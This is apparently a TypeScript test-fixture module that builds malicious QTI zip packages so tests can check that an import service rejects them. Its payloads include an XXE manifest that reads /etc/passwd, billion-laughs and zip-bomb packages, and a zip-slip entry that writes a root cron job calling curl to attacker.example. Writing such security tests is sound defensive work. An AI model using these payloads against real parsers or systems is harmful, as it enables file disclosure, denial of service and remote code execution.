import { buildFixtureZip } from './qti-zip';
import {
  QTI_BILLION_LAUGHS_ITEM,
  QTI_CHOICE_ITEM,
  QTI_SAMPLE_PACKAGE,
  QTI_XXE_ITEM,
  qtiManifest,
} from './qti-items';

/**
 * QTI content packages, built at test time (Pass 13).
 *
 * Built rather than committed, deliberately: a decompression bomb checked into
 * the repository is a decompression bomb in every clone and every CI cache, and
 * a reader of these tests can see what the attack IS rather than taking a binary
 * on trust. The same reasoning as `tests/support/mock-judge0.ts` — a stand-in
 * that speaks the real protocol and does nothing dangerous.
 *
 * The archives are written by `./qti-zip.ts` rather than by the service's own
 * writer: an input fixture should be made the way another tool would make it,
 * and an E2E spec cannot import a `server-only` module anyway.
 */

export function qtiPackageBytes(
  files: ReadonlyArray<{ path: string; content: string | Uint8Array }>,
): Uint8Array {
  return buildFixtureZip(files);
}

/** The ordinary package: eight items, one of which is a hotspot. */
export function sampleQtiPackage(): Uint8Array {
  return qtiPackageBytes(QTI_SAMPLE_PACKAGE);
}

/** A package whose manifest is fine and whose third item carries an XXE payload. */
export function xxeQtiPackage(): Uint8Array {
  return qtiPackageBytes([
    {
      path: 'imsmanifest.xml',
      content: qtiManifest([
        { identifier: 'RES-1', href: 'items/good.xml' },
        { identifier: 'RES-2', href: 'items/evil.xml' },
      ]),
    },
    { path: 'items/good.xml', content: QTI_CHOICE_ITEM },
    { path: 'items/evil.xml', content: QTI_XXE_ITEM },
  ]);
}

/** A package whose item is an entity-expansion bomb. */
export function billionLaughsQtiPackage(): Uint8Array {
  return qtiPackageBytes([
    {
      path: 'imsmanifest.xml',
      content: qtiManifest([{ identifier: 'RES-1', href: 'items/lol.xml' }]),
    },
    { path: 'items/lol.xml', content: QTI_BILLION_LAUGHS_ITEM },
  ]);
}

/** The manifest itself is the payload. */
export function xxeManifestQtiPackage(): Uint8Array {
  return qtiPackageBytes([
    {
      path: 'imsmanifest.xml',
      content:
        '<?xml version="1.0"?>\n<!DOCTYPE manifest [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>\n' +
        '<manifest identifier="M"><resources/></manifest>',
    },
    { path: 'items/good.xml', content: QTI_CHOICE_ITEM },
  ]);
}

/**
 * A decompression bomb: one entry that expands far past the per-file ceiling.
 *
 * A megabyte of zeros deflates to about a kilobyte, so the archive is small and
 * the DECLARED expansion is what refuses it — before anything is inflated.
 */
export function zipBombQtiPackage(megabytes = 8): Uint8Array {
  return qtiPackageBytes([
    {
      path: 'imsmanifest.xml',
      content: qtiManifest([{ identifier: 'RES-1', href: 'items/bomb.xml' }]),
    },
    { path: 'items/bomb.xml', content: new Uint8Array(megabytes * 1024 * 1024) },
  ]);
}

/** A package with an entry that points outside itself. */
export function zipSlipQtiPackage(): Uint8Array {
  return qtiPackageBytes([
    {
      path: 'imsmanifest.xml',
      content: qtiManifest([{ identifier: 'RES-1', href: 'items/good.xml' }]),
    },
    { path: 'items/good.xml', content: QTI_CHOICE_ITEM },
    { path: '../../../etc/cron.d/evil', content: '* * * * * root curl http://attacker.example' },
  ]);
}

/** No manifest at all — a directory of item files, which the reader scans. */
export function manifestlessQtiPackage(): Uint8Array {
  return qtiPackageBytes([
    { path: 'q1.xml', content: QTI_CHOICE_ITEM },
    { path: 'notes.txt', content: 'these are my questions' },
  ]);
}
